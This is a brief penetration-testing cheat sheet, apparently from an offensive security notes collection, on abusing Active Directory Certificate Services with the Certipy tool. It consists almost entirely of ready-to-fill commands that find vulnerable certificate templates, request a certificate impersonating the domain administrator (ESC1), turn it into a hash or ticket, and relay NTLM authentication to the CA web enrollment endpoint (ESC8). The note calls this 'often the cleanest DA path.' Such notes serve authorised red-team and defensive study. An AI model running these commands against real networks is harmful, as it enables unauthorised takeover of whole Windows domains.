---
title: AD CS abuse
description: Find vulnerable certificate templates with Certipy, request a certificate as a privileged user (ESC1), and relay to web enrollment (ESC8) — often the cleanest DA path.
status: unverified
origin: privilege-escalation/active-directory-privesc.md §11
related:
  - active-directory/acl-abuse
  - active-directory/delegation-and-coercion
---

```bash
# Find vulnerable templates
certipy find -u USER@DOMAIN -p PASS -dc-ip DC_IP -vulnerable -stdout
# ESC1: template allows SAN + client auth + low-priv enroll → request as DA
certipy req -u USER@DOMAIN -p PASS -ca CA-NAME -template VULN -upn administrator@DOMAIN -dc-ip DC_IP
certipy auth -pfx administrator.pfx -dc-ip DC_IP        # → hash / TGT
# ESC8: NTLM relay to the CA web enrollment endpoint (http)
certipy relay -target http://CA_HOST/certsrv/ -template DomainController
# Other: ESC2/3/4/6/7/9/10/11/13/15 — certipy flags each.
```
